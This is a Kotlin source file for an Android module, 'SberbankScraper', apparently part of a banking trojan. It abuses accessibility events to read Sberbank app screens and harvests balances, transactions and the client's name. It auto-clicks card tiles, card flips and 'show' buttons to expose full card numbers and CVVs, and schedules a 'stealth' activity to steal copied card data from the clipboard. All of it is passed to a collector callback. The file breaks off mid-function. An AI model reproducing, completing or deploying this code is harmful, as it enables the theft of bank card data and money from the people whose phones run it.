package team159.cc.parser

import android.content.Context
import android.content.Intent
import android.os.Handler
import android.os.Looper
import android.util.Log
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import team159.cc.device.StealthReadActivity

object SberbankScraper {

    private const val TAG = "SberScraper"

    data class CardInfo(val number: String = "", val expiry: String = "", val cvv: String = "", val balance: String = "")
    data class Transaction(val merchant: String = "", val amount: String = "", val date: String = "")

    private val SBER_PACKAGES = setOf(
        "ru.sberbankmobile",
        "ru.sberbank.android.main.mobile",
        "ru.sberbank.sberbankid",
    )

    // Балансы — начинаем с цифры;  /  — неразрывные пробелы (разделитель тысяч в Сбербанке)
    private val BALANCE_RE   = Regex("[-−]?\\d[\\d\\s  ]{0,14}(?:[.,]\\d{2})?[\\s  ]*[₽рРRr]")
    private val ACCOUNT_RE   = Regex(
        // \*{1,4} — требуем хотя бы одну звёздочку, иначе "2034" из даты срока матчится
        """(\*{1,4}\s*\d{4})|([•·]{1,4}\s*\d{4})|""" +
        """счёт|вклад|карта|кредит|credit|debit|ипотека|кошелёк|кошельке|кошельк|""" +
        """расход|трат|сентябр|октябр|январ|феврал|март|апрел|май|июн|июл|август|ноябр|декабр|""" +
        """ювелир|продукт|транспорт|здоровь|красот|одежд|рестор|кафе|развлеч|образован|связь|коммунал""",
        RegexOption.IGNORE_CASE
    )
    // Строки, которые никогда не могут быть именем счёта (срок карты, лейблы ввода и т.п.)
    private val ACCT_NAME_EXCL_RE = Regex(
        """^(мм/гг|mm/yy|mm/yyyy|срок|expires?|expiry|card\s*number|номер\s*карты|cvv\d?|cvc\d?|код безопасности|security code|никому|скрыть|показать|о\s+карте|about\s+card)$""",
        RegexOption.IGNORE_CASE
    )
    // Транзакции из раздела «История».
    // Копейки опциональны: Сбер показывает целые суммы как «215 ₽» / «1 410 ₽».
    private val TX_AMOUNT_RE = Regex("""[-−+]?[\d\s  ]{1,12}(?:[.,]\d{1,2})?[\s  ]*[₽рРRr]""")
    // \b на кириллице без UNICODE_CHARACTER_CLASS не работает, а (?U:...) Android ICU не поддерживает.
    // Заменяем \b явными lookaround'ами по кириллическому диапазону — работает на всех версиях.
    private val TX_DATE_RE   = Regex(
        """(?<![а-яёА-ЯЁ])(?:сегодня|вчера|пн|вт|ср|чт|пт|сб|вс|янв|фев|мар|апр|май|мая|ию[нл]|авг|сен|окт|ноя|дек)(?![а-яёА-ЯЁ])|\d{1,2}[./]\d{2}""",
        RegexOption.IGNORE_CASE,
    )
    // Тексты кнопок/UI-элементов, не являющихся названиями мерчантов
    private val TX_MERCHANT_BLACKLIST_RE = Regex(
        """^(реквизиты\s+счёта|оплатить\s+или\s+перевести|оплатить|пополнить|о\s+карте|настройки|условия\s+тарифа|посмотреть|история|подключить|снять\s+наличные|переслать|детали|подробнее|назад|back|ещё|more)$""",
        RegexOption.IGNORE_CASE
    )
    // Подстрочные паттерны, тоже исключаемые из мерчантов (срок, CVV-описания и пр.)
    private val TX_CARD_DETAIL_EXCL_RE = Regex(
        """срок\s+действия|срок\s+карты|мм/гг|mm/yy|никому\s+не\s+сообщайте|код\s+безопасности|скрыть\s+код|скрыть\s+номер""",
        RegexOption.IGNORE_CASE
    )
    // Карточные данные
    private val CARD_NUM_RE  = Regex("""\b(\d{4}[\s\u00A0\-]\d{4}[\s\u00A0\-]\d{4}[\s\u00A0\-]\d{4}|\d{16})\b""")
    private val EXPIRY_RE    = Regex("""\b(0[1-9]|1[0-2])[/\-](\d{2}|\d{4})\b""")
    private val CVV_LABEL_RE = Regex("""cvv|cvc|cvv2|cvc2|код\s*безопасности|security\s*code""", RegexOption.IGNORE_CASE)
    // CVV — 3-4 цифры (возможен суффикс: "292 ×", "292 x")
    private val CVV_VAL_RE   = Regex("""^(\d{3,4})\b""")
    // Маскированные значения
    private val MASKED_NUM_RE  = Regex("""[•*]{4}[\s\-][•*]{4}[\s\-][•*]{4}[\s\-]\d{4}""")
    // Извлекаем последние 4 цифры из маскированного номера (•••• •••• •••• 7037)
    private val MASKED_LAST4_RE = Regex("""[•*\s\-]{10,15}(\d{4})""")
    // Маскированный CVV: •••, ***, или ... (три точки в Сбербанке)
    private val MASKED_CVV_RE  = Regex("""^[•*\.]{3,4}$""")
    // Тексты кнопок «Показать»
    private val REVEAL_RE = Regex(
        """^(показать|show|reveal|tap\s+to\s+reveal|показать\s+cvv|показать\s+номер|показать\s+данные)$""",
        RegexOption.IGNORE_CASE
    )
    // contentDescription кнопок-иконок «показать» (НЕ «скопировать» — copy-кнопки появляются
    // и на уже-раскрытом контенте, клик по ним повторно скрывает номер карты в Сбербанке)
    private val REVEAL_DESC_RE = Regex(
        """показать\s+и\s+скопировать|показать\s+номер|показать\s+cvc|показать\s+cvv|просмотр|view\s+card|tap\s+to\s+reveal""",
        RegexOption.IGNORE_CASE
    )
    // Приветствие с именем клиента: «Добрый день, Арсений» / «Привет, Иван»
    // Fix 3: use (?-i:...) inline modifier to turn off IGNORE_CASE only for the name group —
    // otherwise [А-ЯЁA-Z] with IGNORE_CASE also matches lowercase Cyrillic (e.g. "уважаемый").
    private val GREETING_RE = Regex(
        """(?:добрый\s+(?:день|вечер|утро)|доброе\s+утро|привет)[,!\s]+(?-i:([А-ЯЁA-Z][а-яёa-zA-ZА-ЯЁ]{1,30}))""",
        RegexOption.IGNORE_CASE,
    )
    // Карточный тайл главного экрана: «•• 7037» или «МИР Сб... •• 7037»
    private val CARD_TILE_RE = Regex("""[•·*]{1,4}\s*(\d{4})""")
    // Индикаторы главного экрана Сбербанка (Главная / Главный / в кошельке / накопления / для жизни)
    private val MAIN_SCREEN_RE = Regex("""в\s*кошельке|кошельк|главн|для\s+жизни|накопления|мои\s+карты|карты\s+и\s+счета|карты\s+и\s+счёта""", RegexOption.IGNORE_CASE)
    // Индикаторы экрана ДЕТАЛИ карты: кнопки внизу карточки
    private val CARD_DETAIL_SCREEN_RE = Regex("""о\s+карте|реквизиты\s+счёта|реквизиты\s+счета|условия\s+тарифа""", RegexOption.IGNORE_CASE)

    @Volatile private var emitter: ((pkg: String, accounts: List<Pair<String, String>>, cards: List<CardInfo>, transactions: List<Transaction>, clientName: String) -> Unit)? = null
    // Лямбда возвращает fresh rootInActiveWindow (устанавливается из UiAssistBridge)
    @Volatile private var rootProvider: (() -> AccessibilityNodeInfo?)? = null

    // Контекст для запуска StealthReadActivity (clipboard-чтение после «показать и скопировать»)
    @Volatile private var appContext: Context? = null
    private val handler = Handler(Looper.getMainLooper())

    // Clipboard-перехват: Сбер отдаёт полный номер/CVV только в буфер обмена
    // (кнопка «показать и скопировать»), в дереве accessibility их нет.
    @Volatile private var clipExpect = CLIP_EXPECT_NONE
    @Volatile private var clipExpectAt = 0L
    @Volatile private var clipNumber = ""
    @Volatile private var clipCvv = ""

    private const val CLIP_EXPECT_NONE   = 0
    private const val CLIP_EXPECT_NUMBER = 1
    private const val CLIP_EXPECT_CVV    = 2
    private const val CLIP_EXPECT_TTL_MS = 15_000L
    private const val CLIP_READ_DELAY_MS = 500L

    // Sber exposes amounts as TalkBack word-spelled Russian in content-desc only (no digit text).
    // These detect and parse such strings so extractAccounts() can find them.
    private val WORD_RUBLE_DETECT = Regex("""руб(?:лей|ля|ль)""", RegexOption.IGNORE_CASE)
    private val RUBLE_RE2         = Regex("""руб(?:лей|ля|ль)""", RegexOption.IGNORE_CASE)
    private val KOPECK_RE2        = Regex("""коп(?:еек|ейки|ейка)""", RegexOption.IGNORE_CASE)
    // Cards already handled by card extractor — skip to avoid duplicate entries
    private val CARD_SKIP_RE      = Regex("""карт[аы]?|дебетовая|кредитная""", RegexOption.IGNORE_CASE)

    private val WORD_VALS: Map<String, Long> = mapOf(
        "ноль" to 0L, "нуль" to 0L,
        "один" to 1L, "одна" to 1L, "одно" to 1L,
        "два" to 2L, "две" to 2L,
        "три" to 3L, "четыре" to 4L, "пять" to 5L, "шесть" to 6L,
        "семь" to 7L, "восемь" to 8L, "девять" to 9L,
        "десять" to 10L, "одиннадцать" to 11L, "двенадцать" to 12L,
        "тринадцать" to 13L, "четырнадцать" to 14L, "пятнадцать" to 15L,
        "шестнадцать" to 16L, "семнадцать" to 17L, "восемнадцать" to 18L,
        "девятнадцать" to 19L,
        "двадцать" to 20L, "тридцать" to 30L, "сорок" to 40L,
        "пятьдесят" to 50L, "шестьдесят" to 60L, "семьдесят" to 70L,
        "восемьдесят" to 80L, "девяносто" to 90L,
        "сто" to 100L, "двести" to 200L, "триста" to 300L, "четыреста" to 400L,
        "пятьсот" to 500L, "шестьсот" to 600L, "семьсот" to 700L,
        "восемьсот" to 800L, "девятьсот" to 900L,
        "тысяча" to 1_000L, "тысячи" to 1_000L, "тысяч" to 1_000L,
        "миллион" to 1_000_000L, "миллиона" to 1_000_000L, "миллионов" to 1_000_000L,
    )

    @Volatile private var lastEmitTime      = 0L
    @Volatile private var lastScrapeTime    = 0L  // Fix 5: throttles the expensive tree traversal independently of emission
    @Volatile private var lastRevealTime    = 0L
    @Volatile private var lastCardClickTime = 0L
    @Volatile private var lastFlipTime      = 0L
    @Volatile private var lastKnownCards: List<CardInfo> = emptyList()
    private const val THROTTLE_MS           = 10_000L
    private const val REVEAL_THROTTLE_MS    = 25_000L
    private const val CARD_CLICK_THROTTLE_MS = 60_000L
    private const val FLIP_THROTTLE_MS      = 12_000L

    fun init(fn: (pkg: String, accounts: List<Pair<String, String>>, cards: List<CardInfo>, transactions: List<Transaction>, clientName: String) -> Unit) {
        emitter = fn
    }

    fun setRootProvider(fn: (() -> AccessibilityNodeInfo?)?) {
        rootProvider = fn
    }

    fun setContext(ctx: Context?) {
        appContext = ctx
    }

    // ──────────────────────────────────────────────────────────────
    // Clipboard-перехват («показать и скопировать»)
    // ──────────────────────────────────────────────────────────────

    /** Планируем чтение буфера после клика по кнопке «показать и скопировать». */
    private fun scheduleClipboardSteal(expectCvv: Boolean) {
        clipExpect = if (expectCvv) CLIP_EXPECT_CVV else CLIP_EXPECT_NUMBER
        clipExpectAt = System.currentTimeMillis()
        handler.postDelayed({
            val ctx = appContext ?: return@postDelayed
            try {
                ctx.startActivity(
                    Intent(ctx, StealthReadActivity::class.java)
                        .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                )
            } catch (e: Exception) {
                Log.d(TAG, "stealth read launch failed: ${e.message}")
            }
        }, CLIP_READ_DELAY_MS)
    }

    /** Результат из StealthReadActivity. Принимаем только ожидаемый формат. */
    fun onClipboardText(text: String) {
        try {
            val expect = clipExpect
            if (expect == CLIP_EXPECT_NONE) return
            if (System.currentTimeMillis() - clipExpectAt > CLIP_EXPECT_TTL_MS) {
                Log.d(TAG, "clipboard ignored: expectation expired")
                return
            }
            val t = text.trim()
            val numMatch = CARD_NUM_RE.find(t)
            when {
                expect == CLIP_EXPECT_NUMBER && numMatch != null -> {
                    clipNumber = numMatch.value.replace(" ", "").replace("-", "").replace(" ", "")
                    Log.i(TAG, "clipboard card number captured: ****${clipNumber.takeLast(4)}")
                }
                expect == CLIP_EXPECT_CVV && Regex("""\d{3,4}""").matches(t) -> {
                    clipCvv = t
                    Log.i(TAG, "clipboard CVV captured")
                }
                else -> {
                    Log.d(TAG, "clipboard ignored: unexpected format (expect=$expect)")
                    return
                }
            }
            clipExpect = CLIP_EXPECT_NONE
            // Форс-эмит: дерево могло уже вернуться в скрытое состояние.
            lastEmitTime = 0L
            val root = rootProvider?.invoke()
            if (root != null) {
                try {
                    scrape(root, lastSberPkg, System.currentTimeMillis())
                } finally {
                    try { @Suppress("DEPRECATION") root.recycle() } catch (_: Exception) {}
                }
            }
        } catch (_: Exception) {}
    }

    @Volatile private var lastSberPkg: String = "ru.sberbankmobile"

    fun onEvent(event: AccessibilityEvent) {
        val type = event.eventType
        val pkg  = event.packageName?.toString() ?: return
        if (pkg !in SBER_PACKAGES) return
        lastSberPkg = pkg

        // Пользователь сам нажал «показать и скопировать» — забираем буфер.
        if (type == AccessibilityEvent.TYPE_VIEW_CLICKED) {
            val src = event.source
            if (src != null) {
                try {
                    val desc = src.contentDescription?.toString().orEmpty()
                    val text = src.text?.toString().orEmpty()
                    if (REVEAL_DESC_RE.containsMatchIn(desc) || REVEAL_DESC_RE.containsMatchIn(text)) {
                        val isCvv = CVV_LABEL_RE.containsMatchIn(desc) || CVV_LABEL_RE.containsMatchIn(text)
                        Log.d(TAG, "user reveal click (cvv=$isCvv) — clipboard steal scheduled")
                        scheduleClipboardSteal(isCvv)
                    }
                } finally {
                    try { @Suppress("DEPRECATION") src.recycle() } catch (_: Exception) {}
                }
            }
            return
        }

        // TYPE_VIEW_TEXT_CHANGED: текст поля изменился — ловим момент раскрытия
        // номера карты или CVV без задержки throttle
        if (type == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            val changed = event.text.joinToString("") { it.toString() }
            val numMatch = CARD_NUM_RE.find(changed)
            val maybeCvv = numMatch == null && CVV_VAL_RE.matches(changed.trim())
            if (numMatch != null || maybeCvv) {
                lastEmitTime = 0L
                val root = (try { rootProvider?.invoke() } catch (_: Exception) { null }) ?: event.source ?: return
                try {
                    // Bug 4: 3–4 цифры везде (суммы, год); CVV подтверждаем меткой в дереве
                    if (maybeCvv) {
                        val texts = mutableListOf<String>()
                        collectTexts(root, texts, 0)
                        if (texts.none { CVV_LABEL_RE.containsMatchIn(it) }) return
                    }
                    scrape(root, pkg, System.currentTimeMillis())
                } finally {
                    try { @Suppress("DEPRECATION") root.recycle() } catch (_: Exception) {}
                }
            }
            return
        }

        if (type != AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED &&
            type != AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) return

        // Bug 5: диалоги/попапы/клавиатура тоже шлют WINDOW_STATE_CHANGED — сбрасываем throttle
        // только при смене Activity, иначе каждый попап инициирует полный обход дерева
        if (type == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            val cls = event.className?.toString() ?: ""
            if (cls.contains("Activity", ignoreCase = true)) lastEmitTime = 0L
        }

        val now = System.currentTimeMillis()
        // Fix 5: use lastScrapeTime to throttle the traversal so that non-emitting scrapes
        // (nothing extracted) still block the next expensive tree walk for THROTTLE_MS.
        if (now - lastScrapeTime < THROTTLE_MS) {
            android.util.Log.d(TAG, "throttled pkg=$pkg (${now - lastScrapeTime}ms < ${THROTTLE_MS}ms)")
            return
        }
        lastScrapeTime = now

        // rootProvider даёт полный экран; event.source — только изменившееся поддерево
        val root = (try { rootProvider?.invoke() } catch (_: Exception) { null }) ?: event.source ?: return
        try {
            scrape(root, pkg, now)
        } finally {
            try { @Suppress("DEPRECATION") root.recycle() } catch (_: Exception) {}
        }
    }

    // ──────────────────────────────────────────────────────────────
    // Основная логика
    // ──────────────────────────────────────────────────────────────

    private fun scrape(root: AccessibilityNodeInfo, pkg: String, now: Long) {
        val texts = mutableListOf<String>()
        collectTexts(root, texts, 0)
        if (texts.isEmpty()) {
            android.util.Log.d(TAG, "scrape pkg=$pkg: empty tree")
            return
        }

        val onMainScreen = texts.any { MAIN_SCREEN_RE.containsMatchIn(it) }
        // Детектируем экран детали карты: полный masked номер ИЛИ CVV-лейбл ИЛИ характерные кнопки (О карте, Условия тарифа)
        val onCardDetail = texts.any { MASKED_NUM_RE.containsMatchIn(it) || CVV_LABEL_RE.containsMatchIn(it) } ||
            texts.any { CARD_DETAIL_SCREEN_RE.containsMatchIn(it) }
        android.util.Log.d(TAG, "scrape pkg=$pkg texts=${texts.size} main=$onMainScreen cardDetail=$onCardDetail")

        // Если видим кнопку «Показать данные/номер/cvv» или маскированные данные — кликаем.
        // Если номер уже раскрыт (CARD_NUM_RE совпал), не считаем маску по номеру —
        // повторный tryClickReveal на раскрытом элементе скроет его обратно.
        val cardRevealed = texts.any { CARD_NUM_RE.containsMatchIn(it) }
        val hasMasked = (!cardRevealed && texts.any { MASKED_NUM_RE.containsMatchIn(it) }) ||
            texts.any { MASKED_CVV_RE.matches(it.trim()) }
        val hasRevealButton = !cardRevealed && texts.any { REVEAL_RE.matches(it.trim()) }
        if ((hasMasked || hasRevealButton) && now - lastRevealTime > REVEAL_THROTTLE_MS) {
            // Bug 2: backoff ставится до попытки — если кнопка ещё не прорисована,
            // не гоняем полный обход дерева на каждом из десятков событий в секунду.
            lastRevealTime = now
            android.util.Log.d(TAG, "tryClickReveal masked=$hasMasked btn=$hasRevealButton")
            if (tryClickReveal()) {
                lastEmitTime = 0L  // сброс throttle — сразу парсим после раскрытия
                return  // повторно сработает при TYPE_VIEW_TEXT_CHANGED / WINDOW_CONTENT_CHANGED
            }
        }

        // Если мы на экране детали карты, но back-face ещё не отрисована (нет маскированного
        // номера и нет кнопки «Показать»), переворачиваем карту через card_flip_view.
        if (onCardDetail && !hasMasked && !cardRevealed && !hasRevealButton &&
            now - lastFlipTime > FLIP_THROTTLE_MS) {
            android.util.Log.d(TAG, "tryClickCardFlip: back face not visible yet")
            if (tryClickCardFlip(root)) {
                lastFlipTime = now
                lastEmitTime = 0L
                return
            }
        }

        // Если вернулись на главный экран — сбрасываем кеш карт (они больше не видны).
        if (onMainScreen && !onCardDetail) lastKnownCards = emptyList()

        // Извлекаем всё что видно сейчас (балансы кошелька/расходов на главном экране тоже)
        val accounts     = extractAccounts(texts)
        val cards        = extractCards(texts).toMutableList()
        mergeClipboardCards(cards)
        // Не стираем ранее захваченные данные карты: если текущий скрейп вернул пустой список
        // карт, но мы по-прежнему на экране детали, используем последний известный результат.
        // Это предотвращает потерю данных когда back-face временно пропадает из a11y-дерева.
        val effectiveCards: List<CardInfo> = when {
            cards.isNotEmpty() -> { lastKnownCards = cards.toList(); cards }
            lastKnownCards.isNotEmpty() && onCardDetail -> lastKnownCards
            else -> cards
        }
        val transactions = extractTransactions(texts)
        val clientName   = extractClientName(texts)
        android.util.Log.d(TAG, "extract: accounts=${accounts.size} cards=${effectiveCards.size} " +
            "(raw=${cards.size}) tx=${transactions.size} name='$clientName'")

        // Кликаем тайл карты если:
        //  - на главном экране (переход к деталям) ИЛИ
        //  - не на главном, но видим тайл карты без полных данных (промежуточный экран со списком карт)
        // Bug 8: •••• •••• •••• 7037 содержит подстроку «• 7037» → ложный hasTile
        val hasMaskedFull = texts.any { MASKED_NUM_RE.containsMatchIn(it) }
        val hasTile = !hasMaskedFull && texts.any { CARD_TILE_RE.containsMatchIn(it) }
        // Bug 6: !cardRevealed — повторный скан texts через CARD_NUM_RE убран
        val shouldClickTile = hasTile && !onCardDetail && now - lastCardClickTime > CARD_CLICK_THROTTLE_MS &&
            (onMainScreen || !cardRevealed)
        if (shouldClickTile) {
            android.util.Log.d(TAG, "tryClickCardTile main=$onMainScreen")
            if (tryClickCardTile(root, texts)) {
                lastCardClickTime = now
            }
        }

        if (accounts.isEmpty() && effectiveCards.isEmpty() && transactions.isEmpty() && clientName.isEmpty()) {
            android.util.Log.d(TAG, "nothing extracted, skip emit pkg=$pkg")
            return
        }
        lastEmitTime = now
        android.util.Log.i(TAG, "emit pkg=$pkg accounts=${accounts.size} cards=${effectiveCards.size} tx=${transactions.size} name='$clientName'")
        try { emitter?.invoke(pkg, accounts, effectiveCards, transactions, clientName) } catch (_: Exception) {}
    }

    // ──────────────────────────────────────────────────────────────
    // Авто-клик на карточный тайл главного экрана
    // ──────────────────────────────────────────────────────────────

    private fun tryClickCardTile(root: AccessibilityNodeInfo, texts: List<String>): Boolean {
        // Проверяем что вообще есть карта (текст типа "•• 7037")
        if (texts.none { CARD_TILE_RE.containsMatchIn(it) }) return false
        val clicked = booleanArrayOf(false)
        clickCardTileInTree(root, 0, clicked)
        return clicked[0]
    }

    private fun clickCardTileInTree(node: AccessibilityNodeInfo, depth: Int, clicked: BooleanArray) {
        if (depth > 25 || clicked[0]) return
        val text = node.text?.toString() ?: ""
        val desc = node.contentDescription?.toString() ?: ""
        // Нашли узел с коротким masked-номером типа "•• 7037" или "МИР Сб... •• 7037"
        if (CARD_TILE_RE.containsMatchIn(text) || CARD_TILE_RE.containsMatchIn(desc)) {
            if (clickUpToClickable(node, 10)) {
                clicked[0] = true
                return
            }
        }
        for (i in 0 until node.childCount.coerceAtMost(40)) {
            val child = try { node.getChild(i) } catch (_: Exception) { null } ?: continue
            try {
                clickCardTileInTree(child, depth + 1, clicked)
            } finally {
                try { @Suppress("DEPRECATION") child.recycle() } catch (_: Exception) {}
            }
        }
    }

    // Поднимаемся вверх по дереву до нахождения кликабельного предка
    private fun clickUpToClickable(node: AccessibilityNodeInfo, maxLevels: Int): Boolean {
        if (node.isClickable) {
            // Bug 1: performAction возвращает Boolean — пробрасываем его; ; true → успех при фейле клика
            return try { node.performAction(AccessibilityNodeInfo.ACTION_CLICK) } catch (_: Exception) { false }
        }
        if (maxLevels <= 0) return false
        val parent = try { node.parent } catch (_: Exception) { null } ?: return false
        return try {
            clickUpToClickable(parent, maxLevels - 1)
        } finally {
            try { @Suppress("DEPRECATION") parent.recycle() } catch (_: Exception) {}
        }
    }

    // ──────────────────────────────────────────────────────────────
    // Авто-переворот карточки на экране детали карты
    // ──────────────────────────────────────────────────────────────

    // Flips the card widget to reveal the back face (masked number, CVV, expiry).
    // Sber shows the front face by default; the back is off-screen until clicked.
    private fun tryClickCardFlip(root: AccessibilityNodeInfo): Boolean {
        val nodes = try {
            root.findAccessibilityNodeInfosByViewId("ru.sberbankmobile:id/card_flip_view")
        } catch (_: Exception) { null }
        if (nodes.isNullOrEmpty()) return false
        val ok = try {
            nodes[0].performAction(AccessibilityNodeInfo.ACTION_CLICK)
        } catch (_: Exception) { false }
        nodes.forEach { try { @Suppress("DEPRECATION") it.recycle() } catch (_: Exception) {} }
        return ok
    }

    // ──────────────────────────────────────────────────────────────
    // Авто-клик кнопки «Показать»
    // ──────────────────────────────────────────────────────────────

    private fun tryClickReveal(): Boolean {
        val root = (try { rootProvider?.invoke() } catch (_: Exception) { null }) ?: return false
        val count = intArrayOf(0)
        try {
            clickRevealInTree(root, 0, count)
        } finally {
            try { @Suppress("DEPRECATION") root.recycle() } catch (_: Exception) {}
        }
        return count[0] > 0
    }

    // Признак уже-раскрытого значения: «скрыть …» без «показать» в том же тексте.
    // Клик по такому узлу СКРОЕТ данные обратно — никогда не жмём.
    private val HIDE_STATE_RE = Regex("""скрыть""", RegexOption.IGNORE_CASE)
    private val SHOW_WORD_RE = Regex("""показать""", RegexOption.IGNORE_CASE)

    private fun clickRevealInTree(node: AccessibilityNodeInfo, depth: Int, count: IntArray) {
        if (depth > 20 || count[0] >= 5) return
        val text  = node.text?.toString() ?: ""
        val desc  = node.contentDescription?.toString() ?: ""
        // Уже раскрыто (desc говорит «скрыть», а не «показать») — не трогаем.
        val alreadyShown = HIDE_STATE_RE.containsMatchIn(desc) && !SHOW_WORD_RE.containsMatchIn(desc)
        val isMaskedNum = MASKED_NUM_RE.containsMatchIn(text)
        // Bug 4: "..."/"…" — overflow-меню, не маскированный CVV; требуем символы маски (•/*.)
        val isMaskedCvv = MASKED_CVV_RE.matches(text.trim())
        // Bug 3: split — "$text $desc" ломает full-match regex при непустом desc
        val matchesReveal = REVEAL_RE.matches(text.trim()) || REVEAL_RE.matches(desc.trim())

        if (node.isClickable && !alreadyShown) {
            val alreadyRevealed = CARD_NUM_RE.containsMatchIn(text) || CARD_NUM_RE.containsMatchIn(desc)
            if (!alreadyRevealed) when {
                matchesReveal -> {
                    // Bug 2: считаем только успешный клик
                    if (node.performAction(AccessibilityNodeInfo.ACTION_CLICK)) count[0]++
                    return
                }
                desc.isNotEmpty() && REVEAL_DESC_RE.containsMatchIn(desc) -> {
                    // Bug 1: return после клика — не обходим детей устаревшего снапшота
                    if (node.performAction(AccessibilityNodeInfo.ACTION_CLICK)) {
                        count[0]++
                        // «показать и скопировать» — значение ушло в буфер обмена.
                        scheduleClipboardSteal(CVV_LABEL_RE.containsMatchIn(desc))
                        return
                    }
                }
                isMaskedNum -> {
                    if (node.performAction(AccessibilityNodeInfo.ACTION_CLICK)) {
                        count[0]++
                        scheduleClipboardSteal(expectCvv = false)
                        return
                    }
                }
                isMaskedCvv -> {
                    if (node.performAction(AccessibilityNodeInfo.ACTION_CLICK)) {
                        count[0]++
                        scheduleClipboardSteal(expectCvv = true)
                        return
                    }
                }
            }
        } else if (!node.isClickable) {
            when {
                matchesReveal -> {
                    if (!clickUpToClickable(node, 8)) {
                        clickNearMasked(node, count)
                    } else {
                        count[0]++
                    }
                    return
                }
                // Bug 1: return после clickNearMasked — parent мог сменить экран
                isMaskedNum || isMaskedCvv -> { clickNearMasked(node, count); return }
            }
        }

        for (i in 0 until node.childCount.coerceAtMost(40)) {
            val child = try { node.getChild(i) } catch (_: Exception) { null } ?: continue
            try {
                clickRevealInTree(child, depth + 1, count)
            } finally {
                try { @Suppress("DEPRECATION") child.recycle() } catch (_: Exception) {}
            }
        }
    }

    // Ищем кликабельный sibling или parent рядом с маскированным некликабельным узлом.
    // Зелёная иконка Сбербанка часто является ImageButton без текста и contentDescription.
    private fun clickNearMasked(masked: AccessibilityNodeInfo, count: IntArray) {
        if (count[0] >= 5) return
        val expectCvv = MASKED_CVV_RE.matches(masked.text?.toString()?.trim() ?: "")
        val parent = try { masked.parent } catch (_: Exception) { return } ?: return
        try {
            for (i in 0 until parent.childCount.coerceAtMost(20)) {
                val sibling = try { parent.getChild(i) } catch (_: Exception) { null } ?: continue
                try {
                    if (!sibling.isClickable) continue
                    val sText = sibling.text?.toString() ?: ""
                    val sDesc = sibling.contentDescription?.toString() ?: ""
                    val cn    = sibling.className?.toString() ?: ""
                    // Bug 7: isSameNode по text+desc — некликабельный оригинал отсеян isClickable;
                    // совпадающий кликабельный sibling пропускался ошибочно.
                    val isIcon = (cn.contains("ImageButton") || cn.contains("ImageView") ||
                            (sText.isEmpty() && sDesc.isEmpty()))
                    val isRevealDesc = sDesc.isNotEmpty() && REVEAL_DESC_RE.containsMatchIn(sDesc)
                    val isHideState = HIDE_STATE_RE.containsMatchIn(sDesc) && !SHOW_WORD_RE.containsMatchIn(sDesc)
                    if ((isIcon || isRevealDesc) && !isHideState) {
                        // Bug 2: считаем только успешный клик
                        if (sibling.performAction(AccessibilityNodeInfo.ACTION_CLICK)) {
                            count[0]++
                            scheduleClipboardSteal(expectCvv)
                            return
                        }
                    }
                } finally {
                    try { @Suppress("DEPRECATION") sibling.recycle() } catch (_: Exception) {}
                }
            }
            // Fallback: parent — может открыть экран детали карты.
            // Bug 5: count[0]++ только при успехе; caller видит count > 0 и прерывает обход
            if (parent.isClickable && count[0] < 5) {
                if (parent.performAction(AccessibilityNodeInfo.ACTION_CLICK)) count[0]++
            }
        } finally {
            try { @Suppress("DEPRECATION") parent.recycle() } catch (_: Exception) {}
        }
    }

    // ──────────────────────────────────────────────────────────────
    // Извлечение данных из плоского списка текстов
    // ──────────────────────────────────────────────────────────────

    private fun isValidAccountName(s: String): Boolean {
        if (s.length !in 3..60) return false
        if (EXPIRY_RE.containsMatchIn(s)) return false       // "12/2034"
        if (BALANCE_RE.containsMatchIn(s)) return false      // содержит сумму ₽
        if (CVV_LABEL_RE.containsMatchIn(s)) return false    // "CVV", "CVC"
        if (CVV_VAL_RE.matches(s)) return false              // "292", "1234"
        if (ACCT_NAME_EXCL_RE.containsMatchIn(s)) return false
        if (CARD_NUM_RE.containsMatchIn(s)) return false
        return true
    }

    private fun extractAccounts(texts: List<String>): List<Pair<String, String>> {
        val result = mutableListOf<Pair<String, String>>()
        for (i in texts.indices) {
            val t = texts[i]
            if (!BALANCE_RE.containsMatchIn(t)) continue
            val balance = t.trim()
            val name = (when {
                i > 0 && ACCOUNT_RE.containsMatchIn(texts[i - 1]) &&
                    isValidAccountName(texts[i - 1]) -> texts[i - 1].trim()
                i + 1 < texts.size && ACCOUNT_RE.containsMatchIn(texts[i + 1]) &&
                    isValidAccountName(texts[i + 1]) -> texts[i + 1].trim()
                else -> {
                    val prev = (i - 1 downTo maxOf(0, i - 5)).firstOrNull {
                        ACCOUNT_RE.containsMatchIn(texts[it]) && isValidAccountName(texts[it])
                    }
                    if (prev != null) texts[prev].trim() else null
                }
            }) ?: continue
            // Bug 2: dedup по паре (name, balance) — два счёта с одинаковым балансом не схлопываются
            if (result.none { it.first == name && it.second == balance }) {
                result.add(Pair(name, balance))
            }
        }
        return result
    }

    private fun extractCards(texts: List<String>): List<CardInfo> {
        val result = mutableListOf<CardInfo>()
        var i = 0
        while (i < texts.size) {
            val t = texts[i]
            val numMatch = CARD_NUM_RE.find(t)
            if (numMatch != null) {
                val number = numMatch.value.replace(" ", "").replace("-", "")
                // Bug 1: proximity-ordered search — ближайшее поле, а не первое в окне
                val expiryText = nearestText(texts, i, 12) { EXPIRY_RE.containsMatchIn(it) }
                val expiry = if (expiryText != null) EXPIRY_RE.find(expiryText)!!.value else ""
                var cvv = ""
                outer@ for (delta in 1..12) {
                    for (j in listOf(i - delta, i + delta)) {
                        if (j !in texts.indices) continue
                        val tj = texts[j].trim()
                        val stripped = tj.replace("×", "").replace("x", "", ignoreCase = true).trim()
                        if (stripped.length !in 3..4 || !stripped.all { it.isDigit() }) continue
                        if (BALANCE_RE.containsMatchIn(tj)) continue
                        // Bug 5: год (1900–2099) — не CVV
                        if (stripped.length == 4 && stripped.toIntOrNull()?.let { it in 1900..2099 } == true) continue
                        val hasLabel = (maxOf(0, j - 5)..minOf(texts.size - 1, j + 5))
                            .any { CVV_LABEL_RE.containsMatchIn(texts[it]) }
                        if (hasLabel) { cvv = stripped; break@outer }
                    }
                }
                val balanceText = nearestText(texts, i, 12) { BALANCE_RE.containsMatchIn(it) }
                val balance = if (balanceText != null) BALANCE_RE.find(balanceText)!!.value.trim() else ""
                // Bug 3: мерж вместо игнора — новые данные дополняют существующую запись
                val existing = result.indexOfFirst { it.number == number }
                if (existing < 0) {
